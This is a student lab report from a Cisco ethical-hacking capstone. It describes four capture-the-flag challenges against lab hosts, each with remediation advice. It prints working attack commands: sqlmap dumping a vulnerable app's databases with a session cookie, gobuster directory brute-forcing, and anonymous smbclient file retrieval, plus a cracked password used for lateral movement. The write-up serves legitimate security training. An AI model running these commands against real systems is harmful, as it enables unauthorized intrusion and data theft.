# CEH Lab Report — Final Capstone Activity (Cisco)

## Challenges (as provided)
- **Challenge 1** – Use SQL injection to find a flag file.  
- **Challenge 2** – Use web server vulnerabilities to investigate directories and find a flag file.  
- **Challenge 3** – Exploit open Samba shares to access a flag file.  
- **Challenge 4** – Analyze a Wireshark capture file to find the location of a file containing flag information.

---

## 1. Executive summary
- **Lab:** Final Capstone Activity (Student Version)  
- **Date:** 13-10-2025  
- **Scope:** Complete the four lab challenges (SQLi, web directories, Samba shares, PCAP analysis) across simulated hosts in the course environment.  
- **Result:** All four challenges were completed: flags were discovered via SQL injection, directory discovery, SMB share access, and PCAP analysis. The report documents PoCs, impact, and prioritized remediation.

---

## 2. Scope & Rules of Engagement
- **Targets (lab):** `10.6.6.100`, `10.6.6.23`, `10.6.6.14`, `172.17.0.2`.  
- **Allowed actions:** Reconnaissance, scanning, exploitation (PoC), and post-exploitation within the controlled lab.  
- **Excluded/Prohibited:** Destructive actions outside lab scope.

---

## 3. Methodology (high level)
Phases followed:
1. **Reconnaissance** — host discovery and port/service identification.  
2. **Scanning & Enumeration** — web directory fuzzing, SMB share enumeration, and PCAP analysis.  
3. **Vulnerability Analysis** — manual verification of SQL injection, directory listing, and SMB access.  
4. **Exploitation (PoC)** — perform SQLi to extract data, access discovered pages/files, and read SMB-shared files.  
5. **Post-Exploitation** — use retrieved credentials to access internal hosts, retrieve flag files, and collect evidence.  
6. **Reporting** — document findings, PoCs, impact, and remediation.

---

## 4. Technical Findings

### Challenge 1 — SQL injection to find a flag file (High)
- **Target:** Web app on `10.6.6.100` (DVWA, security = low).  
- **Activity / PoC:** Injected SQL payloads into the vulnerable input field to enumerate the `users` table and extract password hashes.  

- **Commands (step 1):**  
```bash
sqlmap -u 'http://10.6.6.100/vulnerabilities/sqli/?id=1&Submit=Submit' \
  --cookie="PHPSESSID=mbh3ivpk1dedgbrbifnri3tj64; security=low" --dbs
```

- **Commands (step 2):**  
```bash
sqlmap -u 'http://10.6.6.100/vulnerabilities/sqli/?id=1&Submit=Submit' \
  --cookie="PHPSESSID=mbh3ivpk1dedgbrbifnri3tj64; security=low" -D dvwa --dump-all
```

- **Result / Evidence:** Retrieved Gordon Brown’s password hash and cracked it to `abc123`.  
  Used the credential to access `172.17.0.2` and read `/home/gordon/hkxisx.txt` containing flag `<REDACTED_FLAG>`.

- **Screenshots:**
  ![CH1 sqlmap output](screenshots/challenge1-sqlmap-output.png)
  ![CH1 user details](screenshots/challenge1-user-details.png)
  ![CH1 post exploit](screenshots/challenge1-post-exploit.png)
  ![CH1 flag](screenshots/challenge1-flag.png)

- **Impact:** Credential compromise → lateral movement to internal host and sensitive file access.  
- **Immediate remediation:** Parameterized queries / prepared statements, input validation, least-privilege DB accounts, WAF.

---

### Challenge 2 — Web server directory investigation to find a flag (Medium)
- **Target:** `10.6.6.100`  
- **Activity / PoC:** Performed directory enumeration and inspected discovered pages; found `/docs/user_form.html` via directory listing.

- **Command (run):**  
```bash
gobuster dir -u http://10.6.6.100 -t 70 \
  -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt --ne
```

- **Screenshots:**
  ![CH2 gobuster output](screenshots/challenge2-gobuster-output.png)
  ![CH2 directory listing](screenshots/challenge2-directory-listing.png)
  ![CH2 flag](screenshots/challenge2-flag.png)

- **Impact:** Information disclosure that aids further discovery and exploitation.  
- **Immediate remediation:**  
  - Disable directory listing.  
  - Restrict access to sensitive directories and ensure proper index files.  
  - Avoid storing sensitive files in the web root or make them access-controlled.

---

### Challenge 3 — Exploit open Samba shares to access a flag (Medium)
- **Target:** `10.6.6.23`  
- **Activity / PoC:** Enumerated SMB shares and accessed an anonymously readable share (`print$`) to retrieve a flagged file.

- **Commands (run):**
```bash
# Scan for open ports and services
sudo nmap -sS -A -p- 10.6.6.23

# List shares (anonymous)
smbclient -L //10.6.6.23

# Download flagged file from print$
smbclient //10.6.6.23/print$ -N -c "cd OTHER; mget taxes.txt"
```

- **Result / Evidence:** Retrieved `print$/OTHER/taxes.txt` containing flag `<REDACTED_FLAG>`.

- **Screenshots:**
  ![CH3 smbclient listing](screenshots/challenge3-smbclient-output.png)
  ![CH3 flag file](screenshots/challenge3-flag.png)

- **Impact:** Unauthorized access to files via misconfigured SMB shares; potential data leakage and lateral movement risk.  
- **Immediate remediation:**  
  - Disable anonymous SMB access and require authentication.  
  - Apply proper ACLs to shares and files.  
  - Restrict SMB to trusted networks and enable SMB signing/logging.

---

### Challenge 4 — Analyze Wireshark capture to locate a file with flag info (Medium)
- **Target:** PCAP file `SA.pcap` referencing traffic between `10.6.6.1` (source) and `10.6.6.14` (destination).  
- **Activity / PoC:** Opened the capture in **Wireshark**, applied the display filter  
  `ip.src == 10.6.6.1 && http.request.method == "GET"`  
  to isolate HTTP GET requests from the source host. Followed the relevant TCP stream to analyze the full HTTP request and response.

- **Manual Steps (performed):**
  1. Opened **Wireshark** and loaded `SA.pcap`.  
  2. Applied display filter: `ip.src == 10.6.6.1 && http.request.method == "GET"`.  
  3. Identified an HTTP GET request to `/data`.  
  4. Browsed each directory in the browser.  
  5. Located `accounts.xml` containing the flag.

- **Result / Evidence:** The file `accounts.xml` contained the flag `<REDACTED_FLAG>`.  

- **Screenshots:**
  ![CH4 filtered HTTP GETs](screenshots/challenge4-packet-analysis.png)
  ![CH4 directory listing](screenshots/challenge4-directory-listing.png)
  ![CH4 flag](screenshots/challenge4-flag.png)

- **Impact:** Sensitive file content transmitted over unencrypted HTTP could be intercepted or exposed during transit.  
- **Immediate remediation:**  
  - Enforce HTTPS/TLS and enable HSTS.  
  - Avoid sending sensitive files in plaintext.  
  - Restrict network exposure and enforce authentication for internal file access.
